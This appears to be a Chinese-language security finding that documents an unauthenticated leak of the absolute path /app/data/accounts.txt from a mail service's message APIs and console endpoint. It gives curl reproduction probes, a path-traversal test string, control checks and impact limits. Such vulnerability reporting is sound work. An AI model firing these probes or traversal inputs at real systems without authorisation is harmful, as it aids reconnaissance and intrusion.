# 收件工作台未认证 → 500 原样回显服务器绝对路径 /app/data/accounts.txt

> 两种入口、同一条泄露物、同一个数据源常量。本条把两条独立 finding 合并：
> **A. 取信接口族**（`/api/messages`、`/api/mailbox/messages`、`/api/web/messages`、`/show/{token}/{email}`，task#204 / finding 2007）—— 500 + `detail` 里带路径。
> **B. 控制台 op 分发**（`POST /console/api.php` → `{"op":"import_start"}`，task#204 / finding 2753）—— 200 + `message` 里带同一条路径，**且泄露发生在参数校验之前**。
> 注意：B 与 kb#27621（`/console/api.php` 零鉴权 `op=boot` 签发 `ic_s` 会话）是**同端点不同缺陷**，勿混条。

## 一句话
后端把"账号数据源"硬编码在 `/app/data/accounts.txt`，该文件缺失时把**服务器内部绝对路径**原样写进响应体。只泄露路径与文件名，不含文件内容/邮件数据 → low，但为后续路径穿越 / 任意文件读 / 备份枚举提供精确落点。

## 前置条件
1. 目标高位端口 HTTP 明文可达（本例 `http://<target>:8010`）。
2. **无需任何账号 / Cookie / Authorization**。
3. 必须直连：`curl --noproxy '*'`（走代理会改写响应或得代理页 = 假阴性）。

## A. 取信接口族（四入口，任一命中即可定性）

```bash
H=http://<target>:8010

# 1) GET 取信（主判据）
curl -sS --noproxy '*' -D - "$H/api/messages?token=probe123&email=probe@example.com&limit=3"

# 2) GET 邮箱列表（独立实现，排除单接口偶发）
curl -sS --noproxy '*' -D - "$H/api/mailbox/messages?token=probe123&email=probe@example.com&limit=3&sync_new=false"

# 3) POST Web 取信（另一 HTTP 方法/控制器）
curl -sS --noproxy '*' -D - -X POST "$H/api/web/messages" \
  -H 'Content-Type: application/json' \
  -d '{"credential":"probe@example.com----probe123","limit":3,"sync_new":false,"include_code":true}'

# 4) /show 静态路径式入口
curl -sS --noproxy '*' -D - "$H/show/probe/probe@example.com?limit=3"
```
命中：
```
HTTP/1.1 500
{"detail":"Account source file not found: /app/data/accounts.txt"}
```
（四入口同一句，约 66B。）

**旁证（证明是"校验后才读文件"而非路由不存在）**
```bash
curl -sS --noproxy '*' "$H/show/probe/y?limit=3"   # → 400 {"detail":"Invalid email: y"}
```
非法邮箱先拿到 400 参数校验错误 ⇒ 路由真实存在且已进入业务逻辑。

## B. 控制台 op 分发（同一路径，但泄露在参数校验之前）

后端真实形态先确认（`.php` 是伪装）：
```bash
curl -sS --noproxy '*' -D - "$H/console/api.php"
# → 405 Method Not Allowed / allow: POST / server: uvicorn / {"detail":"Method Not Allowed"}
```

主判据（零 Cookie、三字段全缺仍进 handler）：
```bash
curl -sS --noproxy '*' -X POST "$H/console/api.php" \
  -H 'Content-Type: application/json' -d '{"op":"import_start"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# → 200 / 84B
# {"status":"error","message":"Account source file not found: /app/data/accounts.txt"}
```

**证明路径是硬编码常量（请求侧不可改写）**：以下变体全部 byte-identical（200/84B），且提交的任何路径值都没出现在响应里——
```bash
# 类型全错
-d '{"op":"import_start","text":12345,"import_batch_at":"not-a-date","start_order":"abc"}'
# 追加路径字段
-d '{"op":"import_start","path":"/tmp/zz_probe.txt","file":"/tmp/zz_probe.txt","output":"/tmp/zz_probe.txt","target":"/tmp/zz_probe.txt"}'
# query 侧追加
"$H/console/api.php?path=/tmp/zz_probe.txt&file=/tmp/zz_probe.txt"
# text 内嵌穿越串
-d '{"op":"import_start","text":"../../../../app/data/accounts.txt"}'
```
实测 10 个变体全部同一句、同一体积 ⇒ **任意写 / 内容可控判死**（不是可注入的路径参数）。

**未知 op 的 401 是兜底文案，不是会话过期**（必须做这一发对照，否则会误判"鉴权生效"）：
```bash
curl -sS --noproxy '*' -X POST "$H/console/api.php" -H 'Content-Type: application/json' -d '{"op":"zz_nonexist_op"}'
# → 401 / 73B {"status":"error","message":"页面状态已失效，请刷新重试。"}
# 同一 cookie jar 紧接着打 {"op":"boot"} → 200 / 187B 正常 ctx ⇒ 会话有效，401 是未知 op 的默认兜底
```
另：`{"op":"import_status"}` 缺 job_id → 200 / 52B `{"status":"error","message":"Import job not found."}`。

## 判据速查
| 现象 | 结论 |
|---|---|
| 500 + `detail` 含 `/app/data/accounts.txt`（A 族四入口） | 未认证 + 路径泄露成立 |
| 200 + `message` 含同一路径（B 族 import_start，三字段全缺） | 泄露点在参数校验**之前**，路径为硬编码常量 |
| 提交 path/file/output 后路径不变 | 不可由请求侧改写（判死任意写） |
| 未知 op → 401，但同 cookie 的 boot 仍 200 | 401 是兜底，非会话失效 |
| 任一入口回 401/403，或 500/200 体不含绝对路径 | 本条不成立 |

## 影响与边界（如实）
- 泄露物：应用部署根目录假定（`/app`）、数据目录（`data`）、账号数据源文件名（`accounts.txt`）。
- 不泄露：文件内容、邮件正文、账号口令、配置、堆栈。
- 价值：确认服务运行于容器且账户导入源固定为 `/app/data/accounts.txt`；一旦该文件存在，即为"固定路径读取"假设提供路径前提；同宿主多端口部署时可按 `/app` 前缀推测其他服务工作目录。
- 未执行真实导入、未覆盖或删除任何文件；B 族未落任何键。
- 定级 **low**。

## 失败常见原因
1. **走代理** → 响应被改写 / 返回代理页，看不到原文（最常见）。
2. **端口打错**：同宿主常有 5601 / 8010 / 8200 / 9898 等多个独立系统，别串台。
3. **用 HTTPS 打 HTTP 端口** → TLS 握手失败。
4. **参数名写错**（A 族 `token`/`email`/`limit`/`sync_new`/`credential` 是必填集合，缺项会得 422/400 而不是 500）。
5. **把 B 族未知 op 的 401 当成"鉴权生效"** → 必须用同 cookie 的 `boot` 做对照。
6. **数据源文件实际存在** → A 族会返回正常数据而不是 500；此时应转为评估"未认证直接取信"本身的访问控制面（不再属于本条）。

## 证伪条件
- 四接口在无凭据时返回 401/403 而非 500；
- 或响应体不含绝对路径（如仅 `Internal Server Error`）；
- 或 import_start 返回的路径随提交的 path/file/output/target 或 text 内嵌路径变化（出现 `/tmp/zz_probe.txt`）。